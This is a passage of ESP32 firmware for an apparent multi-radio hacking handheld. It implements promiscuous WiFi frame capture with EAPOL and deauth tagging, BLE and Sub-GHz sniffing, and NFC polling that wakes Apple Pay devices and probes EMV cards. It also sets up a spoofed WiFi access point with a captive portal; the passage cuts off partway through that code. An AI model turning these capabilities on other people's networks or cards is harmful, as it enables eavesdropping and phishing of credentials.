static unsigned long activeScanLastMs = 0;
static String activeScanName = String();
// Active scan RTOS task handle (only one may exist at a time)
static TaskHandle_t activeScanTask = NULL;

// Task runner that executes the active scan kind in a loop until stopped.
static void active_scan_task_runner(void *param) {
  (void)param;
  const TickType_t delayTick = pdMS_TO_TICKS(activeScanIntervalMs ? activeScanIntervalMs : 2000);
  while (activeScan != SCAN_NONE) {
    // perform one iteration according to activeScan
    switch (activeScan) {
      case SCAN_WIFI_SNIFFER: {
        // WiFi scanning DISABLED in RTOS task context.
        // WiFi.scanNetworks() activates the WiFi radio which conflicts
        // with ADC2 pins (GPIO 11-18) used by SPI radios, and is not
        // safe to call from a non-main task. WiFi scanning is handled
        // by runWifiBleScanTasks() called from the main loop.
        break;
      }
      case SCAN_BLE: {
        // BLE scanning DISABLED in RTOS task context.
        // BLEScan::start() is NOT thread-safe and conflicts with the
        // BLE GATT server (connection drops, crashes, watchdog resets).
        // BLE scanning must only be triggered from the main loop when
        // no GATT client is connected.
        break;
      }
      case SCAN_SUBGHZ: {
        // NOTE: Do NOT call runTransceiverPollTasks() from this RTOS task!
        // It accesses SPI buses which are not thread-safe. The main loop
        // already calls runTransceiverPollTasks() via events_process_one().
        // Just signal that subghz scanning is active; the main-loop poll
        // handles the actual SPI communication.
        break;
      }
      default:
        break;
    }
    // delay between iterations
    vTaskDelay(delayTick);
  }
  // cleanup and delete task
  TaskHandle_t self = xTaskGetCurrentTaskHandle();
  if (self) vTaskDelete(self);
}

static void stop_active_scan_internal();
static void start_active_scan_internal(ActiveScanKind kind, bg_task_fn_t fn, unsigned long intervalMs, const char *name);

// forward-declare internal response helper used throughout this file
static void bluetooth_send_response_internal(const String &payload, const String &inReplyTo = String());

static void scan_loop_tick() {
  if (activeScanFn == nullptr) return;
  unsigned long now = millis();
  if (activeScanLastMs == 0 || now - activeScanLastMs >= activeScanIntervalMs) {
    activeScanLastMs = now;
    activeScanFn();
  }
}

static void start_active_scan_internal(ActiveScanKind kind, bg_task_fn_t fn, unsigned long intervalMs, const char *name) {
  // stop any existing scan first
  if (activeScan != SCAN_NONE) stop_active_scan_internal();
  activeScan = kind;
  activeScanFn = fn;
  activeScanIntervalMs = intervalMs;
  activeScanLastMs = 0;
  activeScanName = name ? String(name) : String();
  Serial.print("Started background scan: "); Serial.println(activeScanName);
  // spawn RTOS task to run the scan loop
  if (activeScanTask != NULL) {
    vTaskDelete(activeScanTask);
    activeScanTask = NULL;
  }
  BaseType_t res = xTaskCreate(active_scan_task_runner, "active_scan", 8 * 1024, NULL, 1, &activeScanTask);
  if (res != pdPASS) {
    Serial.println("Failed to create active_scan task");
    activeScan = SCAN_NONE;
    activeScanTask = NULL;
  }
}

static bool g_apSpooferActive = false;
static wifi_event_id_t g_apEventId = 0;
static WiFiUDP g_captiveDns;
static WiFiServer g_captiveHttp(80);
static bool g_captiveActive = false;

static void stop_active_scan_internal() {
  if (activeScan == SCAN_NONE) return;
  Serial.print("Stopping background scan: "); Serial.println(activeScanName);

  // clear scan-specific flags that older code may rely on
  if (activeScan == SCAN_SUBGHZ) scanningRadio = false;
  if (activeScan == SCAN_NFC_POLL) readingNfc = false;
  if (activeScan == SCAN_JAMMER_DETECT) {
    jammerDetectResetBaseline();
  }
  if (activeScan == SCAN_WIFI_CAPTURE) {
    esp_wifi_set_promiscuous(false);
    esp_wifi_set_promiscuous_rx_cb(nullptr);
    Serial.println("[WiFiCapture] promiscuous mode disabled");
    wifiMqttResume(); // reconnect managed WiFi now that radio is free
  }
  if (activeScan == SCAN_WIFI_SPOOFER && g_apSpooferActive) {
    esp_wifi_set_promiscuous(false);
    esp_wifi_set_promiscuous_rx_cb(nullptr);
    if (g_captiveActive) {
      g_captiveDns.stop();
      g_captiveHttp.stop();
      g_captiveActive = false;
    }
    if (g_apEventId) {
      WiFi.removeEvent(g_apEventId);
      g_apEventId = 0;
    }
    WiFi.softAPdisconnect(true);
    g_apSpooferActive = false;
    Serial.println("[WiFiSpoofer] SoftAP stopped");
  }

  activeScan = SCAN_NONE;
  activeScanFn = nullptr;
  activeScanIntervalMs = 1000;
  activeScanLastMs = 0;
  activeScanName = String();
  // delete task if exists
  if (activeScanTask != NULL) {
    vTaskDelete(activeScanTask);
    activeScanTask = NULL;
  }
}

// ── WiFi Capture (Wireshark) file-scope state ──
struct WifiCapFrame {
  unsigned long ts;
  uint8_t src[6];
  uint8_t dst[6];
  uint8_t type;    // 0=mgmt, 1=ctrl, 2=data
  uint8_t subtype;
  uint16_t len;
  int8_t rssi;
  uint8_t channel;
  uint8_t previewLen;
  uint8_t preview[128];
};
static const int WCAP_RING_SIZE = 64;
static EXT_RAM_BSS_ATTR WifiCapFrame wifiCapRing[WCAP_RING_SIZE];
static volatile int wifiCapHead = 0;
static volatile int wifiCapTail = 0;
static bool wifiCapHopping = true;
static uint8_t wifiCapCurrentChannel = 1;

static void wifiCaptureRxCb(void *buf, wifi_promiscuous_pkt_type_t pktType) {
  (void)pktType;
  const wifi_promiscuous_pkt_t *pkt = (wifi_promiscuous_pkt_t *)buf;
  if (!pkt || pkt->rx_ctrl.sig_len < 16) return;

  int nextHead = (wifiCapHead + 1) % WCAP_RING_SIZE;
  if (nextHead == wifiCapTail) return;

  WifiCapFrame &f = wifiCapRing[wifiCapHead];
  f.ts = millis();
  const uint8_t *frame = pkt->payload;
  uint16_t capLen = (uint16_t)pkt->rx_ctrl.sig_len;
  if (capLen >= 16) {
    memcpy(f.dst, frame + 4, 6);
    memcpy(f.src, frame + 10, 6);
  } else {
    memset(f.dst, 0, 6);
    memset(f.src, 0, 6);
  }
  uint8_t fc0 = frame[0];
  f.type = (fc0 >> 2) & 0x03;
  f.subtype = (fc0 >> 4) & 0x0F;
  if (f.type == 0) {
    g_wifiMgmtBurst = g_wifiMgmtBurst + 1;
    if (f.subtype == 0x0C || f.subtype == 0x0A) {
      g_wifiDeauthCount = g_wifiDeauthCount + 1;
    }
  }
  f.len = capLen;
  f.rssi = pkt->rx_ctrl.rssi;
  f.channel = pkt->rx_ctrl.channel;
  uint8_t pLen = (capLen > sizeof(f.preview)) ? (uint8_t)sizeof(f.preview) : (uint8_t)capLen;
  f.previewLen = pLen;
  memcpy(f.preview, frame, pLen);

  wifiCapHead = nextHead;
}

static const char *wifiSubtypeName(uint8_t type, uint8_t sub) {
  if (type == 0) {
    switch (sub) {
      case 0x00: return "AssocReq";
      case 0x01: return "AssocResp";
      case 0x04: return "ProbeReq";
      case 0x05: return "ProbeResp";
      case 0x08: return "Beacon";
      case 0x0A: return "Disassoc";
      case 0x0B: return "Auth";
      case 0x0C: return "Deauth";
      case 0x0D: return "Action";
      default:   return "Mgmt";
    }
  }
  if (type == 1) {
    switch (sub) {
      case 0x0B: return "RTS";
      case 0x0C: return "CTS";
      case 0x0D: return "ACK";
      default:   return "Ctrl";
    }
  }
  if (type == 2) return (sub & 0x08) ? "QoS" : "Data";
  return "Frame";
}

// Helper used by dispatch_command_key to start/stop by command key
static void start_scan_for_key(const String &key, const JsonObject *params = nullptr) {
  if (key == CMD_WIFI_SNIFFER_START) {
    start_active_scan_internal(SCAN_WIFI_SNIFFER, [](){
      unsigned long t0 = millis();
      esp_wifi_set_promiscuous(false);
      if (WiFi.getMode() == WIFI_MODE_NULL) {
        WiFi.mode(WIFI_STA);
      }
      WiFi.scanDelete();
      int n = WiFi.scanNetworks(false, true, false, 200, 0);
      unsigned long elapsedMs = millis() - t0;
      JsonDocument out;
      out["scan_ms"] = elapsedMs;
      JsonArray arr = out["Networks"].to<JsonArray>();
      if (n > 0) {
        for (int i = 0; i < n && i < 12; ++i) {
          JsonObject it = arr.add<JsonObject>();
          String ssid = WiFi.SSID(i);
          String bssid = WiFi.BSSIDstr(i);
          it["ssid"] = ssid;
          it["rssi"] = WiFi.RSSI(i);
          it["bssid"] = bssid;
          it["ch"] = WiFi.channel(i);
          const char *gcat = nullptr, *gwhy = nullptr;
          if (gov_sig_match_wifi(bssid.c_str(), ssid.c_str(), &gcat, &gwhy)) {
            JsonObject g = it["gov"].to<JsonObject>();
            g["cat"] = gcat;
            g["why"] = gwhy;
          }
          if (arr.size() > 1 && measureJson(out) > 450) {
            arr.remove(arr.size() - 1);
            String s; serializeJson(out, s);
            notifyStatus(s.c_str());
            out.clear();
            out["scan_ms"] = elapsedMs;
            arr = out["Networks"].to<JsonArray>();
            JsonObject retry = arr.add<JsonObject>();
            retry["ssid"] = ssid;
            retry["rssi"] = WiFi.RSSI(i);
            retry["bssid"] = bssid;
            retry["ch"] = WiFi.channel(i);
            if (gcat && gwhy) {
              JsonObject g = retry["gov"].to<JsonObject>();
              g["cat"] = gcat;
              g["why"] = gwhy;
            }
          }
        }
      }
      String s; serializeJson(out, s);
      notifyStatus(s.c_str());
      WiFi.scanDelete();
    }, 3500, "wifi_sniffer");
    bluetooth_send_response_internal("wifi.sniffer:started");
    return;
  }

  // ── WiFi Capture (Wireshark-style promiscuous packet capture) ──
  if (key == CMD_WIFI_CAPTURE_START) {
    wifiCapHopping = true;
    wifiCapCurrentChannel = 1;
    if (params && params->containsKey("channel")) {
      int ch = (*params)["channel"].as<int>();
      if (ch >= 1 && ch <= 13) {
        wifiCapCurrentChannel = (uint8_t)ch;
        wifiCapHopping = false;
      }
    }

    wifiMqttSuspend();
    esp_wifi_set_promiscuous(false);
    if (g_activeTransport == XPORT_BLE) {
      WiFi.softAPdisconnect(false);
      WiFi.mode(WIFI_STA);
      WiFi.disconnect(false, false);
    } else if (WiFi.getMode() == WIFI_MODE_NULL) {
      WiFi.mode(WIFI_STA);
    } else if (WiFi.getMode() == WIFI_AP) {
      WiFi.mode(WIFI_AP_STA);
    }
    esp_wifi_set_channel(wifiCapCurrentChannel, WIFI_SECOND_CHAN_NONE);

    wifiCapHead = 0;
    wifiCapTail = 0;

    esp_wifi_set_promiscuous_rx_cb(wifiCaptureRxCb);
    esp_wifi_set_promiscuous(true);

    start_active_scan_internal(SCAN_WIFI_CAPTURE, [](){
      if (wifiCapHopping) {
        wifiCapCurrentChannel++;
        if (wifiCapCurrentChannel > 13) wifiCapCurrentChannel = 1;
        esp_wifi_set_channel(wifiCapCurrentChannel, WIFI_SECOND_CHAN_NONE);
      }

      int count = 0;
      JsonDocument doc;
      JsonArray frames = doc["wifi_capture"].to<JsonObject>()["frames"].to<JsonArray>();
      while (wifiCapTail != wifiCapHead && count < 6) {
        WifiCapFrame &f = wifiCapRing[wifiCapTail];
        JsonObject fo = frames.add<JsonObject>();
        fo["t"] = f.ts;
        char srcMac[18], dstMac[18];
        snprintf(srcMac, sizeof(srcMac), "%02X:%02X:%02X:%02X:%02X:%02X",
                 f.src[0], f.src[1], f.src[2], f.src[3], f.src[4], f.src[5]);
        snprintf(dstMac, sizeof(dstMac), "%02X:%02X:%02X:%02X:%02X:%02X",
                 f.dst[0], f.dst[1], f.dst[2], f.dst[3], f.dst[4], f.dst[5]);
        fo["src"] = srcMac;
        fo["dst"] = dstMac;
        const char *proto = "???";
        switch (f.type) {
          case 0: proto = "MGMT"; break;
          case 1: proto = "CTRL"; break;
          case 2: proto = "DATA"; break;
        }
        fo["proto"] = proto;
        fo["sub"] = f.subtype;
        fo["len"] = f.len;
        fo["rssi"] = f.rssi;
        fo["ch"] = f.channel;

        String info = wifiSubtypeName(f.type, f.subtype);
        if (f.type == 0) {
          uint8_t ieOff = (f.subtype == 0x08 || f.subtype == 0x05) ? 36 :
                          (f.subtype == 0x04 ? 24 : (f.subtype == 0x00 ? 28 : 0));
          if (ieOff > 0 && f.previewLen > ieOff + 2 && f.preview[ieOff] == 0x00) {
            uint8_t sLen = f.preview[ieOff + 1];
            uint8_t avail = (uint8_t)(f.previewLen - (ieOff + 2));
            if (sLen > avail) sLen = avail;
            if (sLen > 0) {
              String ssid;
              for (uint8_t k = 0; k < sLen; k++) {
                char c = (char)f.preview[ieOff + 2 + k];
                if (c >= 32 && c <= 126) ssid += c;
              }
              if (ssid.length() > 0) info += String(" \"") + ssid + "\"";
            }
          } else if (f.subtype == 0x0B && f.previewLen >= 30) {
            uint16_t seq = (uint16_t)f.preview[26] | ((uint16_t)f.preview[27] << 8);
            info += String(" seq=") + String(seq);
          } else if ((f.subtype == 0x0C || f.subtype == 0x0A) && f.previewLen >= 26) {
            uint16_t reason = (uint16_t)f.preview[24] | ((uint16_t)f.preview[25] << 8);
            info += String(" reason=") + String(reason);
          }
        } else if (f.type == 2 && f.previewLen >= 34) {
          uint8_t llcOff = (f.subtype & 0x08) ? 26 : 24;
          if (f.previewLen >= llcOff + 8 && f.preview[llcOff] == 0xAA && f.preview[llcOff + 1] == 0xAA) {
            uint16_t eth = ((uint16_t)f.preview[llcOff + 6] << 8) | f.preview[llcOff + 7];
            if (eth == 0x888E) info += " EAPOL";
            else if (eth == 0x0800) info += " IPv4";
            else if (eth == 0x86DD) info += " IPv6";
            else if (eth == 0x0806) info += " ARP";
          }
        }
        fo["info"] = info;

        String hexStr;
        hexStr.reserve(f.previewLen * 2);
        for (uint8_t k = 0; k < f.previewLen; k++) {
          char hx[3];
          snprintf(hx, sizeof(hx), "%02X", f.preview[k]);
          hexStr += hx;
        }
        fo["hex"] = hexStr;

        wifiCapTail = (wifiCapTail + 1) % WCAP_RING_SIZE;
        count++;
      }
      if (count > 0) {
        String s;
        serializeJson(doc, s);
        notifyStatus(s.c_str());
      }
    }, 250, "wifi_capture");
    bluetooth_send_response_internal("wifi.capture:started");
    return;
  }

  if (key == CMD_BLE_SCAN_START) {
    extern int g_bleRssiThreshold;
    int thresh = -100;
    if (params && params->containsKey("rssi_threshold")) {
      thresh = (*params)["rssi_threshold"].as<int>();
      if (thresh < -120) thresh = -120;
      if (thresh > 0) thresh = 0;
    }
    g_bleRssiThreshold = thresh;
    set_scan_modulation_single("BLE");
    // BLE scanning runs from the main loop scan_loop_tick(), NOT an RTOS task.
    // Continuous 2s windows with zero blind gap: report strongest packets then
    // immediately start the next window.
    static unsigned long g_bleScanReportAt = 0;
    g_bleScanReportAt = 0;
    start_active_scan_internal(SCAN_BLE, [](){
      unsigned long now = millis();
      if (g_bleScanReportAt == 0) {
        blescanner_devices.clear();
        blescanner_scan(); // 2s passive+duplicate scan
        g_bleScanReportAt = now + 2200;
        return;
      }
      if ((long)(now - g_bleScanReportAt) >= 0) {
        // Sort strongest RSSI first so remote packets right next to ESP32 are never truncated
        std::sort(blescanner_devices.begin(), blescanner_devices.end(),
                  [](const blescanner_Device &a, const blescanner_Device &b) {
                    return a.rssi > b.rssi;
                  });
        JsonDocument out;
        JsonArray arr = out["Devices"].to<JsonArray>();
        for (size_t i = 0; i < blescanner_devices.size() && i < 12; ++i) {
          const auto &dev = blescanner_devices[i];
          JsonObject d = arr.add<JsonObject>();
          d["name"]  = dev.name;
          d["addr"]  = dev.address;
          d["rssi"]  = dev.rssi;
          d["manuf"] = dev.manufacturer;
          d["svc"]   = dev.deviceType;
          d["raw"]   = dev.rawHex;
          const char *gcat = nullptr, *gwhy = nullptr;
          if (gov_sig_match_ble(dev.address.c_str(), dev.name.c_str(),
                                dev.manufacturer.c_str(), dev.deviceType.c_str(),
                                &gcat, &gwhy)) {
            JsonObject g = d["gov"].to<JsonObject>();
            g["cat"] = gcat;
            g["why"] = gwhy;
          }
          if (arr.size() > 1 && measureJson(out) > 450) {
            arr.remove(arr.size() - 1);
            String s; serializeJson(out, s);
            notifyStatus(s.c_str());
            out.clear();
            arr = out["Devices"].to<JsonArray>();
            JsonObject r = arr.add<JsonObject>();
            r["name"]  = dev.name;
            r["addr"]  = dev.address;
            r["rssi"]  = dev.rssi;
            r["manuf"] = dev.manufacturer;
            r["svc"]   = dev.deviceType;
            r["raw"]   = dev.rawHex;
            if (gcat && gwhy) {
              JsonObject g = r["gov"].to<JsonObject>();
              g["cat"] = gcat;
              g["why"] = gwhy;
            }
          }
        }
        String s; serializeJson(out, s);
        notifyStatus(s.c_str());
        // Immediately kick off the next 2s scan window (no blind gap)
        blescanner_devices.clear();
        blescanner_scan();
        g_bleScanReportAt = millis() + 2200;
      }
    }, 200, "ble_scan");
    bluetooth_send_response_internal("ble.scan:started");
    return;
  }

  if (key == CMD_SUBGHZ_READ_START) {
    // optional params:
    // {
    //   frequency_khz|frequency_mhz,
    //   top_frequency_mhz|top_freq_mhz,
    //   bottom_frequency_mhz|bot_frequency_mhz,
    //   modulation,
    //   modulation_one,
    //   modulation_two
    // }
    float topMHz = 0.0f;
    float botMHz = 0.0f;
    String mod1 = "OOK";
    String mod2 = "2-FSK";

    if (params && params->containsKey("frequency_khz")) {
      long fk = (*params)["frequency_khz"].as<long>();
      if (fk > 0) {
        scanFrequency = ((float)fk) / 1000.0; // store as MHz
        topMHz = scanFrequency;
      }
    } else if (params && params->containsKey("frequency_mhz")) {
      float fm = (*params)["frequency_mhz"].as<float>();
      if (fm > 0.0) {
        scanFrequency = fm;
        topMHz = fm;
      }
    }

    if (params && params->containsKey("top_frequency_mhz")) {
      float v = (*params)["top_frequency_mhz"].as<float>();
      if (v > 0.0f) topMHz = v;
    } else if (params && params->containsKey("top_freq_mhz")) {
      float v = (*params)["top_freq_mhz"].as<float>();
      if (v > 0.0f) topMHz = v;
    }

    if (params && params->containsKey("bottom_frequency_mhz")) {
      float v = (*params)["bottom_frequency_mhz"].as<float>();
      if (v > 0.0f) botMHz = v;
    } else if (params && params->containsKey("bot_frequency_mhz")) {
      float v = (*params)["bot_frequency_mhz"].as<float>();
      if (v > 0.0f) botMHz = v;
    }

    if (params && params->containsKey("modulation")) {
      const char *m = (*params)["modulation"];
      if (m) {
        mod1 = String(m);
        mod2 = String(m);
      }
    }

    if (params && params->containsKey("modulation_one")) {
      const char *m = (*params)["modulation_one"];
      if (m) mod1 = String(m);
    }
    if (params && params->containsKey("modulation_two")) {
      const char *m = (*params)["modulation_two"];
      if (m) mod2 = String(m);
    }

    if (topMHz <= 0.0f) topMHz = 433.0f;
    if (botMHz <= 0.0f) botMHz = 400.0f;
    if (topMHz < botMHz) {
      float t = topMHz;
      topMHz = botMHz;
      botMHz = t;
    }

    // Detect if LoRa modulation is requested
    bool isLoRa = (mod1.equalsIgnoreCase("LoRa") || mod2.equalsIgnoreCase("LoRa"));

    if (isLoRa) {
      // LoRa mode: only scan with the LLCC68 module, disable CC1101
      if (loraTx) {
        loraTx->setTopFrequency(topMHz);
        loraTx->setBotFrequency(botMHz);
      }
      set_scan_modulation_pair("LoRa", "LoRa");

      // Initialize the LLCC68 at the center of the range using smart HW profile
      float centerFreq = (topMHz + botMHz) / 2.0f;
      int16_t loraState = loraSmartBegin(centerFreq);
      if (loraState != RADIOLIB_ERR_NONE) {
        Serial.printf("[SubGHz] LoRa begin(%.1f) FAIL state=%d\n", centerFreq, loraState);
        bluetooth_send_response_internal("subghz.read:lora_init_fail");
        return;
      }
      Serial.printf("[SubGHz] LoRa scan mode: %.1f-%.1f MHz\n", botMHz, topMHz);

      start_active_scan_internal(SCAN_SUBGHZ, [](){ loraRead(); }, 2000, "subghz_lora_read");
    } else {
      // CC1101 mode: scan with both radios
      if (cc1101Tx) {
        cc1101Tx->setTopFrequency(topMHz);
        cc1101Tx->setBotFrequency(botMHz);
        cc1101Tx->setModulation(mod1);
      }
      if (cc1101Tx2) {
        cc1101Tx2->setTopFrequency(topMHz);
        cc1101Tx2->setBotFrequency(botMHz);
        cc1101Tx2->setModulation(mod2);
      }
      set_scan_modulation_pair(mod1, mod2);

      // use existing cc1101Read() which is non-blocking and reports via notifyStatus
      start_active_scan_internal(SCAN_SUBGHZ, [](){ cc1101Read(); }, 2000, "subghz_read");
    }
    scanningRadio = true; // keep compatibility with older handlers
    bluetooth_send_response_internal("subghz.read:started");
    return;
  }

  // ── Sub-GHz Packet Sniffer (subghz.record.start) ──
  // Parks on frequencies and captures raw packet data above RSSI threshold.
  // Params: { top_frequency_mhz, bottom_frequency_mhz, modulation, rssi_threshold }
  if (key == CMD_SUBGHZ_RECORD_START) {
    extern float sniffer_top_mhz, sniffer_bot_mhz;
    extern int   sniffer_rssi_threshold;
    extern String sniffer_modulation;
    extern String sniffer_modulation_two;
    extern bool   sniffer_use_lora;

    float topMHz = 433.0f, botMHz = 400.0f;
    String mod = "OOK";
    String mod2 = "2-FSK";
    int rssiThresh = -80;

    if (params) {
      if (params->containsKey("top_frequency_mhz"))
        topMHz = (*params)["top_frequency_mhz"].as<float>();
      if (params->containsKey("bottom_frequency_mhz"))
        botMHz = (*params)["bottom_frequency_mhz"].as<float>();
      if (params->containsKey("frequency_mhz") && topMHz <= 0.0f)
        topMHz = (*params)["frequency_mhz"].as<float>();
      if (params->containsKey("modulation"))
        mod = (*params)["modulation"].as<String>();
      if (params->containsKey("modulation_one"))
        mod = (*params)["modulation_one"].as<String>();
      if (params->containsKey("modulation_two"))
        mod2 = (*params)["modulation_two"].as<String>();
      if (params->containsKey("rssi_threshold"))
        rssiThresh = (*params)["rssi_threshold"].as<int>();
    }
    if (topMHz <= 0.0f) topMHz = 433.0f;
    if (botMHz <= 0.0f) botMHz = 400.0f;
    if (topMHz < botMHz) { float t = topMHz; topMHz = botMHz; botMHz = t; }

    sniffer_top_mhz = topMHz;
    sniffer_bot_mhz = botMHz;
    sniffer_rssi_threshold = rssiThresh;
    sniffer_modulation = mod;
    sniffer_modulation_two = mod2;
    sniffer_use_lora = mod.equalsIgnoreCase("LoRa");

    Serial.printf("[Sniffer] Starting: %.1f-%.1f MHz mod=%s rssi>=%d lora=%s\n",
                  botMHz, topMHz, mod.c_str(), rssiThresh, sniffer_use_lora ? "yes" : "no");

    if (sniffer_use_lora) {
      int16_t loraState = loraSmartBegin((topMHz + botMHz) / 2.0f);
      if (loraState != RADIOLIB_ERR_NONE) {
        Serial.printf("[Sniffer] LoRa begin FAIL state=%d\n", loraState);
        bluetooth_send_response_internal("subghz.record:lora_init_fail");
        return;
      }
      start_active_scan_internal(SCAN_SUBGHZ, [](){ loraSnifferRead(); }, 3000, "subghz_sniffer_lora");
    } else {
      start_active_scan_internal(SCAN_SUBGHZ, [](){ cc1101SnifferRead(); }, 3000, "subghz_sniffer");
    }
    scanningRadio = true;
    bluetooth_send_response_internal("subghz.record:started");
    return;
  }

  if (key == CMD_NRF_SCAN_START) {
    if (!radioOk_nrf24) {
      bluetooth_send_response_internal("{\"nrf_error\":\"nRF24 module not connected (optional)\"}");
      return;
    }
    start_active_scan_internal(SCAN_NRF, [](){
      digitalWrite(CC1101_1_CS, HIGH);
      digitalWrite(PN532SS_PIN, HIGH);
      radio1.startListening();
      char bins[127];
      for (uint8_t ch = 0; ch < 126; ch++) {
        radio1.setChannel(ch);
        delayMicroseconds(130);
        bins[ch] = radio1.testRPD() ? '1' : '0';
      }
      bins[126] = '\0';
      radio1.stopListening();
      digitalWrite(CSN1_PIN, HIGH);
      String s = String("{\"nrf_sweep\":\"") + bins + "\"}";
      notifyStatus(s.c_str());
    }, 350, "nrf_scan");
    bluetooth_send_response_internal("nrf.scan:started");
    return;
  }

  if (key == CMD_OSCILLOSCOPE_START) {
    static int scopePin = ANALOG_PIN;
    static int scopeTrigger = -1;
    uint32_t rateMs = 200;
    scopePin = ANALOG_PIN;
    scopeTrigger = -1;
    if (params) {
      if (params->containsKey("pin")) {
        int p = (*params)["pin"].as<int>();
        if (p >= 1 && p <= 10 && p != 8 && p != 9) scopePin = p;
      }
      if (params->containsKey("rate_ms")) {
        int r = (*params)["rate_ms"].as<int>();
        if (r >= 20 && r <= 2000) rateMs = (uint32_t)r;
      }
      if (params->containsKey("trigger")) {
        int t = (*params)["trigger"].as<int>();
        if (t >= 0 && t <= 4095) scopeTrigger = t;
      }
    }
    start_active_scan_internal(SCAN_OSCILLOSCOPE, [](){
      int raw = analogRead(scopePin);
      if (scopeTrigger >= 0 && raw < scopeTrigger) return;
      JsonDocument out;
      out["analog"] = raw;
      out["pin"] = scopePin;
      if (scopeTrigger >= 0) out["triggered"] = true;
      String s; serializeJson(out, s);
      notifyStatus(s.c_str());
    }, rateMs, "oscilloscope");
    bluetooth_send_response_internal("oscilloscope:started");
    return;
  }

  if (key == CMD_I2C_SCAN_START) {
    start_active_scan_internal(SCAN_I2C, [](){
      i2cScan();
      // i2cScan already calls notifyStatus or updates state; send lightweight ack
      notifyStatus("i2c.scan:iter");
    }, 2000, "i2c_scan");
    bluetooth_send_response_internal("i2c.scan:started");
    return;
  }

  if (key == CMD_NFC_POLL_START) {
    set_scan_modulation_single("NFC");
    digitalWrite(CC1101_1_CS, HIGH);
    digitalWrite(CSN1_PIN, HIGH);
    nfc.SAMConfig();
    digitalWrite(PN532SS_PIN, HIGH);
    start_active_scan_internal(SCAN_NFC_POLL, [](){
      digitalWrite(CC1101_1_CS, HIGH);
      nfc.SAMConfig();
      uint8_t uid[10]; uint8_t uidLength = 0;
      bool found = nfc.readPassiveTargetID(PN532_MIFARE_ISO14443A, uid, &uidLength, 130);
      String tagType = "ISO14443A";
      if (!found) {
        // Send PN532 InCommunicateThru (0x42) + Apple ECP wakeup frame so iPhones/Apple Pay wake up
        uint8_t ecp[] = { 0x42, 0x6A, 0x02, 0xC8, 0x01, 0x00, 0x03, 0x00, 0x02, 0x00, 0x00, 0x00 };
        nfc.sendCommandCheckAck(ecp, sizeof(ecp), 30);
        delay(20);
        found = nfc.readPassiveTargetID(PN532_MIFARE_ISO14443A, uid, &uidLength, 120);
      }
      if (!found) {
        // Probe ISO14443-B (0x03) and FeliCa 212k (0x01)
        if (nfc.readPassiveTargetID(0x03, uid, &uidLength, 70)) {
          found = true;
          tagType = "ISO14443B";
        } else if (nfc.readPassiveTargetID(0x01, uid, &uidLength, 70)) {
          found = true;
          tagType = "FeliCa";
        }
      }
      if (found) {
        if (tagType == "ISO14443A") {
          uint8_t ppse[] = {
            0x00, 0xA4, 0x04, 0x00, 0x0E,
            0x32, 0x50, 0x41, 0x59, 0x2E, 0x53, 0x59, 0x53, 0x2E, 0x44, 0x44, 0x46, 0x30, 0x31, 0x00
          };
          uint8_t apduResp[64]; uint8_t apduLen = sizeof(apduResp);
          if (nfc.inDataExchange(ppse, sizeof(ppse), apduResp, &apduLen) && apduLen >= 2) {
            tagType = "ApplePay/EMV";
          }
        }
        JsonDocument doc;
        String uidStr = "";
        for (uint8_t i = 0; i < uidLength && i < 10; i++) {
          if (uid[i] < 0x10) uidStr += "0";
          uidStr += String(uid[i], HEX);
        }
        doc["Response"]["NfcData"]["uid"] = uidStr;
        doc["Response"]["NfcData"]["type"] = tagType;
        String json; serializeJson(doc, json);
        notifyStatus(json.c_str());
      }
      digitalWrite(PN532SS_PIN, HIGH);
    }, 350, "nfc_poll");
    bluetooth_send_response_internal("nfc.poll:started");
    return;
  }

  if (key == CMD_SENSOR_STREAM_START) {
    // Stream real onboard ESP32-S3 telemetry (no fake/random values).
    start_active_scan_internal(SCAN_SENSOR_STREAM, [](){
      JsonDocument doc;
      doc["sensor"]["temp_c"] = temperatureRead();
      doc["sensor"]["adc_raw"] = analogRead(ANALOG_PIN);
      doc["sensor"]["heap"] = ESP.getFreeHeap();
      doc["sensor"]["uptime_ms"] = millis();
      doc["sensor"]["imu"] = "not_present";
      String s; serializeJson(doc, s);
      notifyStatus(s.c_str());
    }, 200, "sensor_stream");
    bluetooth_send_response_internal("sensor.stream:started");
    return;
  }

  if (key == CMD_STATUS_REPORT_START) {
    unsigned long intervalMs = 5000;
    if (params && params->containsKey("interval_ms")) {
      unsigned long requested = (*params)["interval_ms"].as<unsigned long>();
      if (requested >= 250) intervalMs = requested;
    }
    start_active_scan_internal(SCAN_STATUS_REPORT, [](){
      send_status_snapshot_protobuf();
    }, intervalMs, "status_report");
    bluetooth_send_response_internal("status.reporting:started");
    return;
  }

  if (key == CMD_GPIO_MONITOR_START) {
    start_active_scan_internal(SCAN_GPIO_MONITOR, [](){
      static int prevIr = -1, prevGdo1 = -1, prevGdo2 = -1, prevAdc = -1000;
      int ir   = digitalRead(irrecivepin);
      int gdo1 = digitalRead(CC1101_1_GDO0);
      int gdo2 = digitalRead(CC1101_2_GDO0);
      int adc  = analogRead(ANALOG_PIN);
      if (ir != prevIr || gdo1 != prevGdo1 || gdo2 != prevGdo2 || abs(adc - prevAdc) >= 24) {
        prevIr = ir; prevGdo1 = gdo1; prevGdo2 = gdo2; prevAdc = adc;
        JsonDocument doc;
        JsonObject gm = doc["gpio_monitor"].to<JsonObject>();
        gm["adc_gpio3"]    = adc;
        gm["ir_rx_gpio39"] = ir;
        gm["gdo0_r1"]      = gdo1;
        gm["gdo0_r2"]      = gdo2;
        gm["ts"]           = millis();
        String out; serializeJson(doc, out);
        notifyStatus(out.c_str());
      }
    }, 250, "gpio_monitor");
    bluetooth_send_response_internal("{\"gpio_monitor\":{\"active\":true}}");
    return;
  }

  if (key == CMD_WIFI_SPOOFER_START) {
    static String spoofSsids[4];
    static int spoofCount = 0;
    static uint8_t spoofCh = 6;
    static bool spoofRecord = false;
    static bool spoofCaptive = true;
    spoofCount = 0;
    String raw = "SharkOS-AP";
    String password = "";
    String sec = "OPEN";
    String tech = "bgn";
    bool joinable = true;
    spoofRecord = false;
    spoofCaptive = true;
    if (params) {
      if (params->containsKey("ssids")) raw = (*params)["ssids"].as<String>();
      else if (params->containsKey("ssid")) raw = (*params)["ssid"].as<String>();
      if (params->containsKey("password")) password = (*params)["password"].as<String>();
      if (params->containsKey("security")) sec = (*params)["security"].as<String>();
      if (params->containsKey("tech")) tech = (*params)["tech"].as<String>();
      if (params->containsKey("joinable")) joinable = (*params)["joinable"].as<bool>();
      if (params->containsKey("record")) spoofRecord = (*params)["record"].as<bool>();
      if (params->containsKey("captive")) spoofCaptive = (*params)["captive"].as<bool>();
      int ch = (*params)["channel"] | 6;
      if (ch >= 1 && ch <= 13) spoofCh = (uint8_t)ch;
    }
